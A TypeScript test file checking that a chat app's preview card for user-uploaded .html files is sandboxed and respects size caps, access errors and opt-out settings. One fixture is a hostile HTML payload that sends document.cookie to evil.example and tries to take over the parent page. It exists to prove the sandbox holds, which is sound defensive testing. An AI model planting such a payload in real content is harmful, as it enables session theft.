/**
 * M-4257 (#4971): a person's own .html file on the Hub gets the same preview card as an agent's (htmlFileCards on the
 * row). The card reads the file from its Hub room URL only on a click, and its HTML runs only in the isolated preview
 * frame (sandbox allow-scripts, the preview origin's /frame, no referrer): the page never takes any of it into its own
 * DOM. Malicious or partial HTML is just bytes posted to that frame. The size caps, an access that ended (403/404), a
 * device that turns previews off, and the message leaving the thread are all respected. The real modules (chat-render.js,
 * preview.js, chat-thread.js) in the mini DOM, as tests/web-preview-card-1306.test.ts runs them.
 */
import { afterEach, beforeAll, describe, expect, it, vi } from "vitest";
import { installDom, settle } from "./helpers/mini-dom.js";
import { page, type AppPage } from "./helpers/app-harness.js";
// @ts-expect-error — a JS module of the app, with no types
import { createThread } from "../src/ui/chat-thread.js";

const BOOT = "e".repeat(32), PREVIEW_ORIGIN = "http://127.0.0.1:19281";
let PV: any, panel: any, limits: any;
let current: AppPage | null = null;

beforeAll(async () => {
  // @ts-expect-error — a JS module of the app, with no types
  await import("../src/ui/chat-render.js");
  // @ts-expect-error — a JS module of the app, with no types
  await import("../src/ui/preview.js");
  PV = (globalThis as any).AgendPreview;
  const base = installDom({ storage: { agend_tour_done: "1" } });
  // @ts-expect-error — a JS module of the app, with no types
  panel = await import("../src/ui/panel-chat.js");
  // @ts-expect-error — a JS module of the app, with no types
  limits = await import("../src/ui/shared/html-attachment.js");
  panel.boot({ stream: { on() {} }, boot: { dashboardOrigin: "http://127.0.0.1:19280", previewOrigin: PREVIEW_ORIGIN, previewBoot: BOOT, previewReason: "" },
    deps: { fetch: () => new Promise(() => {}) } });
  base.restore();
});
afterEach(async () => {
  vi.restoreAllMocks();
  PV.stopAll("test-end");
  await current?.unmount();
  current?.restore();
  current = null;
});

const ROOM = "11111111-2222-4333-8444-555555555555", FILE = "a".repeat(32);
const URL_OF = (id: string) => `/hub/v1/rooms/${ROOM}/files/${id.slice(0, 8)}-${id.slice(8, 12)}-4${id.slice(13, 16)}-8${id.slice(17, 20)}-${id.slice(20)}`;
const att = (over: Record<string, unknown> = {}) => ({ id: FILE, name: "report.html", size: 120, mime: "text/html", url: URL_OF(FILE), ...over });
const ts = (id: number) => `2026-01-01T00:00:${String(id).padStart(2, "0")}Z`;
/** A Hub person's post, as hub-room-thread.js maps it (role "user", htmlFileCards). */
const member = (id: number, files: unknown[], text = "", flag = true) => ({ boot: "hub", id, sender: "Bea", role: "user", person: true, text, ts: ts(id), attachments: files,
  ...(flag ? { htmlFileCards: true } : {}) });

function threadAt() {
  current = page({ storage: { agend_html_preview: "on", agend_tour_done: "1" } });
  const doc = current.document;
  const scroller = doc.createElement("div"); scroller.className = "scroller";
  const list = doc.createElement("div"); list.className = "thread";
  scroller.append(list); doc.body.append(scroller);
  const thread = createThread(list, scroller, {
    t: (k: string) => k, tf: (k: string) => k, isUser: (x: any) => x.role === "user", onJump() {}, onEmpty() {},
    setPreviewOptIn() {}, copyText: async () => true, download() {}, toggleWrap() {},
  });
  return { doc, list, thread };
}
/** The Hub file route: `body` for the file (or `status`), every read recorded. */
function files(answer: { body?: string; status?: number }) {
  const reads: Array<{ url: string; init: any }> = [];
  globalThis.fetch = vi.fn(async (url: string, init: any) => {
    reads.push({ url, init });
    const status = answer.status ?? 200;
    return { ok: status < 300, status, arrayBuffer: async () => new TextEncoder().encode(answer.body ?? "").buffer };
  }) as any;
  return reads;
}
const press = async (el: any) => { el.onclick(); await settle(); await settle(); await settle(); };
/** The frame answers ready (its boot id is the server's); what it was sent is in frame.contentWindow.posted. */
function ready(key: string) {
  const frame = PV.liveFrame(key);
  frame.contentWindow = { posted: [] as unknown[], postMessage(m: unknown) { this.posted.push(m); } };
  PV.onMessage({ source: frame.contentWindow, origin: "null", data: { v: 1, type: "ready", ch: null, boot: BOOT } });
  return frame;
}
const KEY = `hub-1:a${FILE}`;

describe("a person's .html file gets the agent's preview card", () => {
  it("with htmlFileCards: one card under the file; the same row without it (the Fleet's own chat) has none; their ```html text stays code", () => {
    const { list, thread } = threadAt();
    thread.render([member(1, [att()], "```html\n<p>block</p>\n```"), member(2, [att({ id: "b".repeat(32), url: URL_OF("b".repeat(32)) })], "", false)]);
    const [withCards, without] = [...list.querySelectorAll(".msg")] as any[];
    expect(withCards.querySelectorAll(".html-card[data-att]")).toHaveLength(1);
    expect(withCards.querySelector(".pv-label").textContent).toBe("chat.pvHtml · report.html");
    expect(withCards.querySelectorAll(".html-card[data-card]")).toHaveLength(0);     // the person's fence: code, no card
    expect(without.querySelectorAll(".html-card")).toHaveLength(0);
    expect(list.querySelectorAll("iframe")).toHaveLength(0);                           // building a card runs nothing
  });
});

describe("its HTML runs only in the isolated frame", () => {
  const MALICIOUS = `<script>parent.document.body.innerHTML="owned";top.location="https://evil.example/?c="+document.cookie;fetch("https://evil.example/x")</script>`
    + `<img src="https://evil.example/p.png" onerror="alert(1)"><iframe src="/hub/v1/rooms/${ROOM}/files/other"></iframe><form action="https://evil.example"><input name=p></form>`;
  const PARTIAL = "<!doctype html><html><head><title>half<body><div><script>var x = '";
  it.each([["malicious", MALICIOUS], ["partial (cut off mid-script)", PARTIAL]])("%s HTML: read on the click from its Hub URL, posted to the sandboxed /frame, never into the page", async (_name, body) => {
    const reads = files({ body });
    const { list, thread } = threadAt();
    thread.render([member(1, [att({ size: body.length })])]);
    expect(reads).toHaveLength(0);                                                     // nothing read to show a card
    await press(list.querySelector(".pv-run"));
    expect(reads.map(r => [r.url, r.init.credentials])).toEqual([[URL_OF(FILE), "same-origin"]]);
    const frame = ready(KEY);
    expect([frame.getAttribute("sandbox"), frame.getAttribute("allow"), frame.getAttribute("referrerpolicy"), frame.src])
      .toEqual(["allow-scripts", "", "no-referrer", `${PREVIEW_ORIGIN}/frame`]);
    expect(frame.contentWindow.posted).toEqual([{ v: 1, type: "render", ch: expect.stringMatching(/^[0-9a-f]{32}$/), html: body }]);
    // Nothing of the file became part of the page: no script, image, form or second frame; only the preview frame.
    expect(list.querySelectorAll("script, img, form, input")).toHaveLength(0);
    expect(list.querySelectorAll("iframe")).toHaveLength(1);
    expect(list.textContent).not.toContain("evil.example");
    expect(PV.running(KEY)).toBe(true);
  });
});

describe("the size caps", () => {
  it("over the 50 MB ceiling: no Preview, the card says so, nothing is read; the download stays", async () => {
    const reads = files({ body: "<p>x</p>" });
    const { list, thread } = threadAt();
    thread.render([member(1, [att({ size: limits.HTML_PREVIEW_MAX + 1 })])]);
    expect((list.querySelector(".pv-run") as any).hidden).toBe(true);
    expect((list.querySelector(".pv-note") as any).textContent).toBe("chat.pvAttOver");
    expect(list.querySelector(`a[href="${URL_OF(FILE)}"]`)).toBeTruthy();
    expect(reads).toHaveLength(0);
  });
  it("over 8 MB: Preview asks first and reads nothing; Preview anyway reads it and runs it", async () => {
    const reads = files({ body: "<p>big</p>" });
    const { list, thread } = threadAt();
    thread.render([member(1, [att({ size: limits.HTML_PREVIEW_ASK + 1 })])]);
    await press(list.querySelector(".pv-run"));
    expect(reads).toHaveLength(0);
    expect((list.querySelector(".pv-anyway") as any).hidden).toBe(false);
    await press(list.querySelector(".pv-anyway"));
    expect(reads).toHaveLength(1);
    expect(ready(KEY).contentWindow.posted).toEqual([{ v: 1, type: "render", ch: expect.stringMatching(/^[0-9a-f]{32}$/), html: "<p>big</p>" }]);
  });
});

describe("a change of access or permission", () => {
  it.each([[403, "chat.pvAttFailed"], [404, "chat.pvAttGone"]])("the Hub answers %i (no longer in the room, file removed): the card says so and nothing runs", async (status, said) => {
    files({ status });
    const { list, thread } = threadAt();
    thread.render([member(1, [att()])]);
    await press(list.querySelector(".pv-run"));
    expect((list.querySelector(".pv-note") as any).textContent).toBe(said);
    expect([PV.running(KEY), list.querySelectorAll("iframe").length]).toEqual([false, 0]);
  });
  it("previews turned off on this device while the card is shown: Preview goes, nothing runs", async () => {
    const reads = files({ body: "<p>x</p>" });
    const { list, thread } = threadAt();
    thread.render([member(1, [att()])]);
    expect((list.querySelector(".pv-run") as any).hidden).toBe(false);
    PV.setOptIn(false); thread.refreshCards();
    expect((list.querySelector(".pv-run") as any).hidden).toBe(true);
    (list.querySelector(".pv-run") as any).onclick(); await settle();
    expect([reads.length, PV.running(KEY)]).toEqual([0, false]);
  });
  it("a running preview stops when its message leaves the thread (removed, or the room's access ended)", async () => {
    files({ body: "<p>x</p>" });
    const { list, thread } = threadAt();
    thread.render([member(1, [att()])]);
    await press(list.querySelector(".pv-run")); ready(KEY);
    expect(PV.running(KEY)).toBe(true);
    thread.render([]);
    expect([PV.running(KEY), list.querySelectorAll("iframe").length]).toEqual([false, 0]);
  });
});
